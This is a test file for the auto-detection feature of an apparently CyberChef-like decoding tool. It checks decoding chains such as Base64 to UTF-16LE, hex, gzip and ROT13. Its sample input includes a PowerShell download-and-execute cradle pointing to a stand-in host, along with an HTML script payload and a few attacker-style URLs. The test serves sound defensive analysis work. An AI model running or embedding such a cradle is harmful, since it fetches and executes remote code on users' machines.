import { describe, it, expect } from 'vitest';
import { gzipSync, zlibSync, zipSync, deflateSync } from 'fflate';
import '../src/lib/registry';
import { suggest } from '../src/lib/engine/magic';
import { classifyBytes, renderControls, utf16Kind } from '../src/lib/engine/util';

const enc = new TextEncoder();
const utf16le = (s: string) => { const b = new Uint8Array(s.length * 2); for (let i = 0; i < s.length; i++) { b[i * 2] = s.charCodeAt(i) & 255; b[i * 2 + 1] = s.charCodeAt(i) >> 8; } return b; };
const utf16be = (s: string) => { const b = utf16le(s); for (let i = 0; i < b.length; i += 2) [b[i], b[i + 1]] = [b[i + 1], b[i]]; return b; };
const b64 = (b: Uint8Array) => { let s = ''; for (const x of b) s += String.fromCharCode(x); return btoa(s); };
const hex = (b: Uint8Array) => [...b].map((x) => x.toString(16).padStart(2, '0')).join(' ');
const chain = async (data: string | Uint8Array) => (await suggest(typeof data === 'string' ? enc.encode(data) : data))?.steps.map((s) => s.op === 'Decode text' ? `Decode text (${s.args[0]})` : s.op) ?? null;

const PS = '\n$out = New-Object System.Net.WebClient; $out.DownloadString("http://update-check.example/a.ps1") | Invoke-Expression\n';
const TXT = 'The SOC team found the admin password in the log file from the web server.';

describe('auto-detect suggestions', () => {
  it('PowerShell -enc: Base64 → UTF-16LE (the screenshot case)', async () => {
    expect(await chain(b64(utf16le(PS)))).toEqual(['From Base64', 'Decode text (UTF-16LE)']);
  });
  it('raw UTF-16LE / BE bytes', async () => {
    expect(await chain(utf16le(PS))).toEqual(['Decode text (UTF-16LE)']);
    expect(await chain(utf16be(PS))).toEqual(['Decode text (UTF-16BE)']);
  });
  it('single-step encodings', async () => {
    const cases: [string, string][] = [
      [b64(enc.encode(TXT)), 'From Base64'],
      [b64(enc.encode(TXT)).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '') + '-_x', 'From Base64'],
      [hex(enc.encode(TXT)), 'From Hex'],
      [[...enc.encode('admin pass')].map((x) => x.toString(2).padStart(8, '0')).join(' '), 'From Binary'],
      [[...enc.encode('Hello the world')].join(' '), 'From Decimal'],
      ['KRUGKICTJ5BSA5DFMFWSAZTPOVXGIIDUNBSSAYLENVUW4IDQMFZXG53POJSA====', 'From Base32'],
      ['https%3A%2F%2Fevil.example%2Flogin%3Fuser%3Dadmin%26pass%3D1', 'URL Decode'],
      ['&lt;script&gt;alert(&quot;the admin&quot;)&lt;/script&gt;', 'From HTML Entity'],
      ['\\x48\\x65\\x6c\\x6c\\x6f\\x20\\x74\\x68\\x65\\x20\\x61\\x64\\x6d\\x69\\x6e', 'Unescape string'],
      ['\\u0048\\u0065\\u006c\\u006c\\u006f the admin', 'Unescape Unicode Characters'],
      ['hxxps[://]evil[.]example[.]com/login', 'Fang URL'],
      ['eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJhZG1pbiJ9.abc', 'JWT Decode'],
      ['.... . .-.. .-.. --- / - .... . .-. .', 'From Morse Code'],
      ['Gur NQZVA cnffjbeq vf va gur ybt svyr sebz gur jro freire', 'ROT13'],
    ];
    for (const [input, op] of cases) expect([input, (await chain(input))?.[0]]).toEqual([input, op]);
  });
  it('multi-step chains', async () => {
    expect(await chain(b64(gzipSync(enc.encode(TXT.repeat(4)))))).toEqual(['From Base64', 'Gunzip']);
    expect(await chain(hex(zlibSync(enc.encode(TXT.repeat(4)))))).toEqual(['From Hex', 'Zlib Inflate']);
    expect(await chain(b64(enc.encode(b64(enc.encode(TXT)))))).toEqual(['From Base64', 'From Base64']);
    expect(await chain(gzipSync(enc.encode(TXT)))).toEqual(['Gunzip']);
    expect(await chain(zipSync({ 'a.txt': enc.encode(TXT) }))).toEqual(['List ZIP contents']);
    expect(await chain(deflateSync(enc.encode(TXT.repeat(3))))).toEqual(['Raw Inflate']);
  });
  it('does not nag on ordinary data', async () => {
    for (const plain of [TXT, 'ສະບາຍດີ ທີມງານ SOC', 'สวัสดีครับ', '{"user":"admin","ok":true}', '2026-12-18 10:00:01 login ok', 'deadbeef', 'password123']) {
      expect([plain, await chain(plain)]).toEqual([plain, null]);
    }
    expect(await chain(crypto.getRandomValues(new Uint8Array(512)))).toBeNull();
  });
  it('large Base64 input is sampled safely', async () => {
    const big = b64(utf16le(PS.repeat(800)));
    expect(big.length).toBeGreaterThan(32768);
    expect(await chain(big)).toEqual(['From Base64', 'Decode text (UTF-16LE)']);
  });
});

describe('text classification & rendering', () => {
  it('classifies', () => {
    expect(classifyBytes(enc.encode(TXT))).toBe('text');
    expect(classifyBytes(utf16le(PS))).toBe('controls');
    expect(classifyBytes(crypto.getRandomValues(new Uint8Array(4096)))).toBe('binary');
    expect(utf16Kind(utf16le(PS))).toBe('LE');
    expect(utf16Kind(enc.encode(TXT))).toBeNull();
  });
  it('renders control bytes visibly', () => {
    expect(renderControls(new Uint8Array([0x24, 0, 0x6f, 0, 0x1b, 0x7f, 0x0a]))).toBe('$␀o␀␛␡\n');
  });
});
